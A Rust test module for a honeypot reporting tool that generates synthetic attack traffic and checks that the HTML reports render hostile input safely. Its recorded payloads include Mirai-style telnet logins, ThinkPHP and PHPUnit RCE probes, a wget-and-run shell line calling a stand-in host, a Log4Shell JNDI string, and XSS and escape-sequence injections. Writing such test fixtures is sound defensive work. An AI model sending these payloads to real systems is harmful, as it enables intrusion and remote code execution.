//! The report corpus (spec 18 §5–6): synthetic traffic, like what a honeypot sees plus strings
//! aimed at the report itself, recorded into a data folder, run, and reported. The browser tests
//! open what it writes. Addresses are from the documentation ranges (RFC 5737, RFC 3849).
//!
//! `cargo xtask ui` runs it with `DRIVEBY_REPORT_FIXTURES` set to a scratch folder:
//! `cargo test -p driveby --bin driveby report_corpus -- --ignored`.

#![allow(clippy::unwrap_used, reason = "test code")]

use std::path::Path;

use driveby_record::event::{Bytes, Close, Conn, ConnId, Dgram, ListenStats, Mode, Stats};
use driveby_record::{Event, JsonlWriter, Micros, SegmentLength, Source, now_micros};

use crate::feeds::testdb;

const MIN: Micros = 60_000_000;
const HOUR: Micros = 60 * MIN;

/// What the corpus tries to run: the browser tests define it and fail if it is ever called.
const CANARY: &str = "__drivebyCanary()";

/// Strings aimed at the report: markup, script, template, and chart-label injection, terminal
/// escapes, bidirectional overrides, and the separators JavaScript treats as line ends.
fn hostile() -> Vec<String> {
    let c = CANARY;
    let mut all = vec![
        format!("</script><script>{c}</script>"),
        format!("<img src=x onerror={c}>"),
        format!("<svg/onload={c}>"),
        format!("javascript:{c}"),
        format!("\"><iframe srcdoc=\"<script>parent.{c}</script>\">"),
        format!("{{{{constructor.constructor('{c}')()}}}}"),
        format!("{{@html '<img src=x onerror={c}>'}}"),
        format!("{{a|rich}}{{b|text}} ${{{c}}}"),
        format!("<!--<script>{c}</script>-->"),
    ];
    all.extend(
        [
            "\u{1b}[2J\u{1b}[31mred\u{1b}[0m\u{7}",
            "\u{202e}gnp.exe\u{202c} \u{2066}isolate\u{2069}",
            "line\u{2028}separator\u{2029}paragraph",
            "<style>*{display:none}</style><link rel=stylesheet href=https://192.0.2.1/x.css>",
            "<meta http-equiv=refresh content=\"0;url=https://192.0.2.1/\">",
            "<a href=\"https://192.0.2.1/\">click</a>",
        ]
        .map(str::to_owned),
    );
    all
}

fn conn(n: u64, src: &str, port: u16, at: Micros, payload: &[u8]) -> Event {
    Event::Conn(Conn {
        v: 1,
        ts: at + 1_000_000,
        seq: 0,
        id: ConnId([u8::try_from(n % 251).unwrap(); 16]),
        start: at,
        end: at + 1_000_000,
        src: src.parse().unwrap(),
        sport: 40000 + u16::try_from(n % 20_000).unwrap(),
        dst: "198.51.100.2".parse().unwrap(),
        dport: port,
        orig_dport: None,
        mode: Mode::Banner,
        preset: None,
        tls: None,
        rx: Bytes(payload.to_vec()),
        rx_len: payload.len() as u64,
        rx_truncated: false,
        rx_omitted: None,
        chunks: Vec::new(),
        tx_len: 0,
        replies: 0,
        greeted: false,
        close: if payload.is_empty() {
            Close::PeerReset
        } else {
            Close::PeerClosed
        },
    })
}

fn dgram(src: &str, port: u16, at: Micros, data: &[u8]) -> Event {
    Event::Dgram(Dgram {
        v: 1,
        ts: at,
        seq: 0,
        src: src.parse().unwrap(),
        sport: 53_000,
        dst: "198.51.100.2".parse().unwrap(),
        dport: port,
        data: Bytes(data.to_vec()),
        len: data.len() as u64,
        truncated: false,
        omitted: None,
    })
}

fn http(path: &str, headers: &[(&str, &str)]) -> Vec<u8> {
    let mut out = format!("GET {path} HTTP/1.1\r\n").into_bytes();
    for (name, value) in headers {
        out.extend_from_slice(format!("{name}: {value}\r\n").as_bytes());
    }
    out.extend_from_slice(b"\r\n");
    out
}

/// The corpus's records, one every few minutes over `hours` hours before `end`.
#[expect(
    clippy::too_many_lines,
    reason = "one list of the corpus's traffic, kind by kind"
)]
fn records(end: Micros, hours: u64) -> Vec<Event> {
    let mut out = Vec::new();
    let start = end - hours * HOUR;
    let hostile = hostile();
    let mut n = 0u64;
    let mut t = start;
    while t < end {
        let i = n;
        n += 1;
        let pick = |list: &[&str]| list[usize::try_from(i).unwrap() % list.len()].to_owned();
        let at = t;
        // Busier by day, and a burst of scans in the last hours.
        t += if (t / HOUR) % 24 < 8 {
            7 * MIN
        } else {
            3 * MIN
        };
        match i % 13 {
            0 => {
                // Research scanners sweeping ports with SYNs that complete and close.
                let src = pick(&["192.0.2.10", "192.0.2.11", "192.0.2.12"]);
                for k in 0..4u16 {
                    let port = [21, 22, 23, 80, 443, 445, 3389, 5900, 8080, 8443]
                        [usize::from((u16::try_from(i % 10).unwrap() + k) % 10)];
                    out.push(conn(n * 10 + u64::from(k), &src, port, at, b""));
                }
            }
            1 | 2 => {
                let src = pick(&["192.0.2.130", "192.0.2.131", "192.0.2.132", "2001:db8::7"]);
                out.push(conn(n, &src, 22, at, b"SSH-2.0-libssh_0.9.6\r\n"));
            }
            3 => {
                let src = pick(&["192.0.2.200", "192.0.2.201", "192.0.2.202"]);
                out.push(conn(
                    n,
                    &src,
                    23,
                    at,
                    b"root\r\nxc3511\r\nenable\r\nsystem\r\nshell\r\nsh\r\n/bin/busybox MIRAI\r\n",
                ));
            }
            4 => {
                let src = pick(&["192.0.2.70", "192.0.2.71"]);
                let payload = pick(&[
                    "GET /index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=md5&vars[1][]=HelloThinkPHP21 HTTP/1.1\r\nHost: 198.51.100.2\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
                    "POST /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1\r\nHost: 198.51.100.2\r\nContent-Length: 24\r\n\r\n<?php echo(md5(\"hi\"));?>",
                    "GET /shell?cd+/tmp;rm+-rf+*;wget+http://203.0.113.66/bins/x.sh;chmod+777+x.sh;sh+x.sh HTTP/1.1\r\nHost: 198.51.100.2\r\nUser-Agent: Hello, world\r\n\r\n",
                    "GET / HTTP/1.1\r\nHost: 198.51.100.2\r\nUser-Agent: ${jndi:ldap://203.0.113.77:1389/Exploit}\r\n\r\n",
                ]);
                out.push(conn(n, &src, 80, at, payload.as_bytes()));
            }
            5 | 6 => {
                let src = pick(&[
                    "198.51.100.5",
                    "198.51.100.6",
                    "198.51.100.7",
                    "198.51.100.200",
                ]);
                let path = pick(&[
                    "/.env",
                    "/wp-login.php",
                    "/.git/config",
                    "/admin/config.php",
                    "/actuator/env",
                ]);
                let payload = http(
                    &path,
                    &[
                        ("Host", "198.51.100.2"),
                        ("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) zgrab/0.x"),
                    ],
                );
                out.push(conn(n, &src, 8080, at, &payload));
            }
            7 => {
                // Everything aimed at the report, in every field a request has.
                let h = &hostile[usize::try_from(i / 13).unwrap() % hostile.len()];
                let mut payload = http(
                    &format!("/{h}"),
                    &[
                        ("Host", h),
                        ("User-Agent", h),
                        ("Referer", "javascript:__drivebyCanary()"),
                        ("X-Forwarded-For", h),
                        ("Cookie", "session=</script>"),
                    ],
                );
                // And bytes that aren't UTF-8.
                payload.extend_from_slice(b"\xff\xfe\xc0\xaf<script>__drivebyCanary()</script>");
                out.push(conn(n, "198.51.100.9", 80, at, &payload));
            }
            8 => {
                let (src, data): (&str, &[u8]) = match i % 3 {
                    0 => ("198.51.100.130", b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x01\x03isc\x03org\x00\x00\xff\x00\x01"),
                    1 => ("198.51.100.131", b"\x17\x00\x03\x2a\x00\x00\x00\x00"),
                    _ => ("198.51.100.132", b"\x00\x01\x00\x00\x00\x01\x00\x00stats\r\n"),
                };
                let port = match i % 3 {
                    0 => 53,
                    1 => 123,
                    _ => 11211,
                };
                out.push(dgram(src, port, at, data));
            }
            9 => {
                let (src, agent) = if i.is_multiple_of(2) {
                    (
                        "203.0.113.5",
                        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
                    )
                } else {
                    (
                        "203.0.113.140",
                        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
                    )
                };
                let payload = http(
                    "/robots.txt",
                    &[("Host", "honeypot.example"), ("User-Agent", agent)],
                );
                out.push(conn(n, src, 80, at, &payload));
            }
            10 => {
                let payload = http(
                    "/",
                    &[
                        ("Host", "198.51.100.2"),
                        (
                            "User-Agent",
                            "Mozilla/5.0 (compatible; GPTBot/1.2; +https://openai.com/gptbot)",
                        ),
                    ],
                );
                out.push(conn(n, "203.0.113.141", 443, at, &payload));
            }
            11 => {
                // Bytes nothing recognizes.
                let data: Vec<u8> = (0..64u8)
                    .map(|b| {
                        b.wrapping_mul(37)
                            .wrapping_add(u8::try_from(i % 200).unwrap())
                    })
                    .collect();
                out.push(conn(n, "203.0.113.20", 4444, at, &data));
            }
            _ => {
                let h = &hostile[usize::try_from(i / 13).unwrap() % hostile.len()];
                let mut payload = format!("SSH-2.0-{h}\r\n").into_bytes();
                payload.truncate(250);
                out.push(conn(n, "192.0.2.210", 2222, at, &payload));
            }
        }
    }
    // The listener's minutes, with a 90-minute outage six hours before the end: nothing is
    // recorded while it is down.
    let down = end - 6 * HOUR..end - 6 * HOUR + 90 * MIN;
    out.retain(|e| !down.contains(&e.ts()));
    let mut minute = start + MIN;
    while minute < end {
        if !down.contains(&minute) {
            out.push(Event::Stats(Stats {
                v: 1,
                ts: minute,
                seq: 0,
                period: MIN,
                listen: Some(ListenStats::default()),
                capture: None,
            }));
        }
        minute += MIN;
    }
    out.sort_by_key(|e| crate::summary::Builder::time_of(e).max(e.ts()));
    out
}

fn install(data: &Path, feed: &str, bytes: &[u8]) {
    let folder = data.join("feeds").join(feed).join("20261201T000000Z");
    std::fs::create_dir_all(&folder).unwrap();
    std::fs::write(folder.join("data"), bytes).unwrap();
    std::fs::write(folder.join("meta.json"), "{}").unwrap();
}

fn feeds(data: &Path) {
    let [script, img, ..] = &hostile()[..] else {
        unreachable!()
    };
    let city = testdb::build(
        "DBIP-City-Lite",
        &[
            (
                "192.0.2.0/26",
                testdb::city("US", "Virginia", "Ashburn", 39.04, -77.49),
            ),
            (
                "192.0.2.64/26",
                testdb::city("CN", "Beijing", "Beijing", 39.9, 116.4),
            ),
            (
                "192.0.2.128/26",
                testdb::city("NL", "North Holland", "Amsterdam", 52.37, 4.89),
            ),
            (
                "192.0.2.192/26",
                testdb::city("BR", "São Paulo", img, -23.55, -46.63),
            ),
            (
                "198.51.100.0/25",
                testdb::city("DE", "Hesse", "Frankfurt", 50.11, 8.68),
            ),
            (
                "198.51.100.128/25",
                testdb::city("RU", "Moscow", "Moscow", 55.75, 37.62),
            ),
            (
                "203.0.113.0/25",
                testdb::city("US", "California", "Mountain View", 37.39, -122.08),
            ),
            (
                "203.0.113.128/25",
                testdb::city("JP", "Tokyo", "Tokyo", 35.68, 139.69),
            ),
            (
                "2001:db8::/32",
                testdb::city("GB", "England", "London", 51.5, -0.12),
            ),
        ],
    );
    let asn = testdb::build(
        "DBIP-ASN-Lite",
        &[
            ("192.0.2.0/26", testdb::asn(64500, "Example Scanning Inc.")),
            ("192.0.2.64/26", testdb::asn(64501, script)),
            ("192.0.2.128/26", testdb::asn(64502, "Example Cloud B.V.")),
            (
                "192.0.2.192/26",
                testdb::asn(64503, "Residencial \u{202e}evil\u{202c} Ltda"),
            ),
            (
                "198.51.100.0/25",
                testdb::asn(64504, "Example Hosting GmbH"),
            ),
            ("198.51.100.128/25", testdb::asn(64505, "Example Telecom")),
            ("203.0.113.0/25", testdb::asn(64506, "Example Search LLC")),
            (
                "203.0.113.128/25",
                testdb::asn(64507, "Example Broadband K.K."),
            ),
            ("2001:db8::/32", testdb::asn(64508, "Example IPv6 Ltd")),
        ],
    );
    install(data, "dbip-city", &city);
    install(data, "dbip-asn", &asn);
    install(
        data,
        "scanners",
        b"192.0.2.10/31 censys\n192.0.2.12/32 shodan\n",
    );
    install(data, "tor-exits", b"198.51.100.200\n");
    install(data, "firehol-level1", b"192.0.2.70/31\n192.0.2.200/30\n");
    install(
        data,
        "googlebot",
        br#"{"creationTime":"2026-12-01T00:00:00","prefixes":[{"ipv4Prefix":"203.0.113.0/29"}]}"#,
    );
}

fn config(dir: &Path) -> driveby_config::Config {
    let text = format!(
        "[sensor]\nid = \"corpus\"\n[storage]\ndata_dir = \"{}\"\n[reports]\ndir = \"{}\"\n\
         [retention]\nsoft_limit = \"1TiB\"\nhard_limit = \"2TiB\"\n\
         [publish]\ntarget = \"rsync\"\n[publish.rsync]\ndestination = \"{}\"\n",
        dir.join("data").display(),
        dir.join("reports").display(),
        dir.join("www").display()
    );
    driveby_config::parse(text.as_bytes()).unwrap().config
}

/// A pcapng block, its body padded to 32 bits.
fn block(out: &mut Vec<u8>, kind: u32, body: &[u8]) {
    let padded = body.len().div_ceil(4) * 4;
    let total = u32::try_from(padded + 12).unwrap();
    out.extend_from_slice(&kind.to_le_bytes());
    out.extend_from_slice(&total.to_le_bytes());
    out.extend_from_slice(body);
    out.resize(out.len() + padded - body.len(), 0);
    out.extend_from_slice(&total.to_le_bytes());
}

/// The start of a capture file: a section and one Ethernet interface.
fn pcapng_header() -> Vec<u8> {
    let mut out = Vec::new();
    let mut shb = 0x1A2B_3C4Du32.to_le_bytes().to_vec();
    shb.extend_from_slice(&[1, 0, 0, 0]);
    shb.extend_from_slice(&u64::MAX.to_le_bytes());
    block(&mut out, 0x0A0D_0D0A, &shb);
    let mut idb = 1u16.to_le_bytes().to_vec();
    idb.extend_from_slice(&[0, 0]);
    idb.extend_from_slice(&256u32.to_le_bytes());
    block(&mut out, 1, &idb);
    out
}

/// An Enhanced Packet Block holding `frame` at `at`.
fn packet(at: Micros, frame: &[u8]) -> Vec<u8> {
    let len = u32::try_from(frame.len()).unwrap();
    let mut epb = 0u32.to_le_bytes().to_vec();
    epb.extend_from_slice(&u32::try_from(at >> 32).unwrap().to_le_bytes());
    epb.extend_from_slice(&u32::try_from(at & 0xffff_ffff).unwrap().to_le_bytes());
    epb.extend_from_slice(&len.to_le_bytes());
    epb.extend_from_slice(&len.to_le_bytes());
    epb.extend_from_slice(frame);
    let mut out = Vec::new();
    block(&mut out, 6, &epb);
    out
}

/// A broadcast ARP request from `ip` at `mac`.
fn arp(mac: [u8; 6], ip: [u8; 4]) -> Vec<u8> {
    let mut f = vec![0xff; 6];
    f.extend_from_slice(&mac);
    f.extend_from_slice(&[0x08, 0x06, 0, 1, 8, 0, 6, 4, 0, 1]);
    f.extend_from_slice(&mac);
    f.extend_from_slice(&ip);
    f.extend_from_slice(&[0; 6]);
    f.extend_from_slice(&[192, 168, 1, 1]);
    f
}

/// A UDP datagram from `ip` at `mac` to the multicast group `group`.
fn multicast(mac: [u8; 6], ip: [u8; 4], group: [u8; 4], port: u16, payload: &[u8]) -> Vec<u8> {
    let [_, g2, g3, g4] = group;
    let mut f = vec![0x01, 0x00, 0x5e, g2 & 0x7f, g3, g4];
    f.extend_from_slice(&mac);
    f.extend_from_slice(&[0x08, 0x00]);
    let total = u16::try_from(28 + payload.len()).unwrap();
    f.extend_from_slice(&[0x45, 0]);
    f.extend_from_slice(&total.to_be_bytes());
    f.extend_from_slice(&[0, 0, 0, 0, 1, 17, 0, 0]);
    f.extend_from_slice(&ip);
    f.extend_from_slice(&group);
    f.extend_from_slice(&port.to_be_bytes());
    f.extend_from_slice(&port.to_be_bytes());
    f.extend_from_slice(&u16::try_from(8 + payload.len()).unwrap().to_be_bytes());
    f.extend_from_slice(&[0, 0]);
    f.extend_from_slice(payload);
    f
}

/// A sensor inside a LAN (R-019): a host scanning it, one reaching for SMB and RDP, chatter, and
/// one source from outside, which in a LAN means a hole in the perimeter. Writes
/// `reports/lan.html`.
fn lan_corpus(dir: &Path, end: Micros) {
    use std::io::Write as _;
    let data = dir.join("lan");
    let raw = data.join("raw/lan");
    std::fs::create_dir_all(&raw).unwrap();
    let oui = data.join("feeds/oui/20261201T000000Z");
    std::fs::create_dir_all(&oui).unwrap();
    std::fs::write(
        oui.join("data"),
        "Registry,Assignment,Organization Name,Organization Address\n\
         MA-L,B827EB,Raspberry Pi Foundation,Mitchell Wood House Caldecote GB CB23 7NU\n",
    )
    .unwrap();
    std::fs::write(oui.join("meta.json"), "{}").unwrap();
    let start = end - 6 * HOUR;
    let mut writer = JsonlWriter::new(raw.clone(), Source::Listen, SegmentLength::M5);
    let mut events = Vec::new();
    for (i, port) in (20..44u16).enumerate() {
        let at = start + i as u64 * MIN;
        events.push(conn(i as u64, "192.168.1.50", port, at, b""));
    }
    for i in 0..6u64 {
        let port = if i % 2 == 0 { 445 } else { 3389 };
        events.push(conn(
            100 + i,
            "192.168.1.60",
            port,
            start + HOUR + i * MIN,
            b"",
        ));
    }
    // From outside, through the router's forward of 22 to 922 (D-078).
    events.push(conn(
        200,
        "203.0.113.80",
        922,
        start + 2 * HOUR,
        b"SSH-2.0-Go
",
    ));
    for mut event in events {
        let at = crate::summary::Builder::time_of(&event).max(event.ts());
        writer.write(&mut event, at).unwrap();
    }
    writer.close().unwrap();
    let mut files = driveby_record::SegmentFiles::new(raw, Source::Capture, SegmentLength::M5);
    files.set_header(pcapng_header());
    let pi = |n: u8| [0xb8, 0x27, 0xeb, 0, 0, n];
    for i in 0..12u64 {
        let at = start + 3 * HOUR + i * 5 * MIN;
        let frame = match i % 3 {
            0 => arp(pi(0x60), [192, 168, 1, 60]),
            1 => multicast(pi(0x70), [192, 168, 1, 70], [224, 0, 0, 251], 5353, b"mdns"),
            _ => multicast(
                pi(0x70),
                [192, 168, 1, 70],
                [239, 255, 255, 250],
                1900,
                b"M-SEARCH * HTTP/1.1\r\n\r\n",
            ),
        };
        let (file, _) = files.file_for(at).unwrap();
        file.write_all(&packet(at, &frame)).unwrap();
    }
    files.close().unwrap();
    let text = format!(
        "[sensor]\nid = \"lan\"\n[storage]\ndata_dir = \"{}\"\n[reports]\ndir = \"{}\"\n\
         [retention]\nsoft_limit = \"1TiB\"\nhard_limit = \"2TiB\"\n\
         [feeds]\nenabled = [\"oui\"]\n\
         [network]\ncontext = \"lan\"\n\
         [[network.forward]]\npublic = 22\nlocal = 922\n\
         [[network.host]]\nname = \"printer\"\naddress = \"192.168.1.60\"\n\
         [[network.host]]\nname = '<img src=x onerror={CANARY}>'\nmac = \"B8:27:EB:00:00:70\"\n",
        data.display(),
        dir.join("lan-reports").display(),
    );
    let config = driveby_config::parse(text.as_bytes()).unwrap().config;
    assert_eq!(
        crate::pipeline::run(&config, false, false),
        std::process::ExitCode::SUCCESS
    );
    let options = super::Options {
        request: crate::period::Request {
            last: Some("24h"),
            ..crate::period::Request::default()
        },
        standalone: false,
        out: Some(&dir.join("reports/lan.html")),
    };
    assert_eq!(
        super::run(&config, &options),
        std::process::ExitCode::SUCCESS
    );
}

/// Builds the corpus's reports in `$DRIVEBY_REPORT_FIXTURES`: what `driveby run` writes (the
/// index, `periods/`, `latest/`, and their published copies in `data/published/`, R-017),
/// `reports/custom/*.html` with the UI beside them,
/// `reports/standalone.html`, `reports/cut.html` (a tiny size budget), and `reports/lan.html` (a
/// sensor inside a LAN, R-019).
#[test]
#[ignore = "run by cargo xtask ui, for the browser tests"]
fn report_corpus() {
    fn last(standalone: bool, out: Option<&Path>) -> super::Options<'_> {
        super::Options {
            request: crate::period::Request {
                last: Some("24h"),
                ..crate::period::Request::default()
            },
            standalone,
            out,
        }
    }
    let Some(dir) = std::env::var_os("DRIVEBY_REPORT_FIXTURES").map(std::path::PathBuf::from)
    else {
        return;
    };
    let _ = std::fs::remove_dir_all(&dir);
    let raw = dir.join("data/raw/corpus");
    std::fs::create_dir_all(&raw).unwrap();
    feeds(&dir.join("data"));
    // Twenty hours ending at the last full hour, but always starting before the last UTC
    // midnight: a day must have closed, or the index has no days to list (late in a UTC day
    // the twenty hours would all fall on the open day).
    let now = now_micros();
    let midnight = now - now % (24 * HOUR);
    let end = (now - now % HOUR - HOUR).min(midnight + 19 * HOUR);
    let mut writer = JsonlWriter::new(raw.clone(), Source::Listen, SegmentLength::M5);
    for mut event in records(end, 20) {
        let at = crate::summary::Builder::time_of(&event).max(event.ts());
        writer.write(&mut event, at).unwrap();
    }
    writer.close().unwrap();
    let mut config = config(&dir);
    assert_eq!(
        crate::pipeline::run(&config, false, false),
        std::process::ExitCode::SUCCESS
    );
    let run = |config: &driveby_config::Config, options: &super::Options<'_>| {
        assert_eq!(super::run(config, options), std::process::ExitCode::SUCCESS);
    };
    run(&config, &last(false, None));
    run(
        &config,
        &last(true, Some(&dir.join("reports/standalone.html"))),
    );
    config.reports.max_data = driveby_config::units::Size(20_000);
    run(&config, &last(false, Some(&dir.join("reports/cut.html"))));
    lan_corpus(&dir, end);
}
